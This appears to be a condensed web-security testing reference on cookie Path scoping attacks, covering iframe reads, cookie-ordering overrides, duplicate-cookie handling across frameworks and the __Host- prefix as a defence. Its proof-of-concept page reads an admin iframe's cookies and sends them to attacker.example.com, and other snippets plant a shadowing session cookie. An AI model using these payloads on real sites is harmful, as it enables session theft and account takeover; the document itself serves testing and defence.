# Cookie Path Scoping Attacks

`Path` attribute is NOT a security boundary. It controls which requests include cookie in `Cookie` header — does NOT prevent same-origin pages from reading it.

## Path Is Not Security Boundary

`Path=/admin` = cookie only **sent** w/ `/admin` sub-path requests. However:
- Page at `/public` embeds `/admin` in iframe, reads `document.cookie` (same origin, no restriction)
- JS on any same-origin page uses `fetch('/admin')` to access cookies
- `Path` is not part of Same-Origin Policy

```html
<!-- PoC: https://example.com/public/attacker.html -->
<iframe id="admin" src="https://example.com/admin/" style="display:none"></iframe>
<script>
document.getElementById('admin').onload = function() {
    let adminCookies = this.contentDocument.cookie;
    fetch('https://attacker.example.com/collect?cookies=' + encodeURIComponent(adminCookies));
};
</script>
```

## Cookie Ordering Manipulation

Multiple same-name cookies w/ different `Path` — browsers send in order:
1. **More-specific path first** — `Path=/app/settings` before `Path=/app` before `Path=/`
2. **Same path: earlier creation time first** (RFC 6265)

Servers typically use **first** value. Attacker w/ more-specific path wins:

```
Cookie: session=ATTACKER_VALUE; session=LEGITIMATE_VALUE
```

```javascript
// Legitimate: session=REAL; Path=/
// Attacker's: session=EVIL; Path=/app (more specific)
document.cookie = "session=EVIL; Path=/app";
// /app/* requests: Cookie: session=EVIL; session=REAL — server reads EVIL
```

## Path-Based Information Leakage

```javascript
const paths = ['/admin', '/billing', '/settings', '/internal', '/debug'];
for (const path of paths) {
    let iframe = document.createElement('iframe');
    iframe.src = `https://example.com${path}`;
    iframe.onload = function() {
        try {
            let cookies = this.contentDocument.cookie;
            if (cookies.includes('visited=')) console.log(`User visited ${path}: ${cookies}`);
        } catch(e) {}
    };
    document.body.appendChild(iframe);
}
```

## Testing

1. Enumerate path-scoped cookies — `Set-Cookie` headers in Caido history w/ non-`/` `Path`
2. Iframe access — embed path from different same-origin page, read `document.cookie`
3. Cookie ordering — set same-name cookie w/ more-specific path, check `Cookie` header ordering
4. Server behavior — first vs. last value for duplicate names

```bash
curl -si "https://example.com/app/" \
  -H "Cookie: session=FIRST; session=SECOND" | head -20
```

## Framework Duplicate Cookie Handling

| Framework | Behavior |
|-----------|----------|
| Express.js (Node) | First wins |
| Flask (Python) | First wins |
| Django (Python) | Last wins |
| PHP | Last wins |
| Spring (Java) | First wins |
| ASP.NET | Config-dependent |
| Ruby on Rails | First wins |

## Key Takeaways

- `Path` = not security boundary — same-origin pages read path-scoped cookies via iframe
- More-specific path first in ordering → XSS can manipulate by setting cookies w/ specific paths
- Framework first/last value behavior varies — test empirically
- Defense: `__Host-` prefix (requires `Path=/`) — prevents path-scoped manipulation
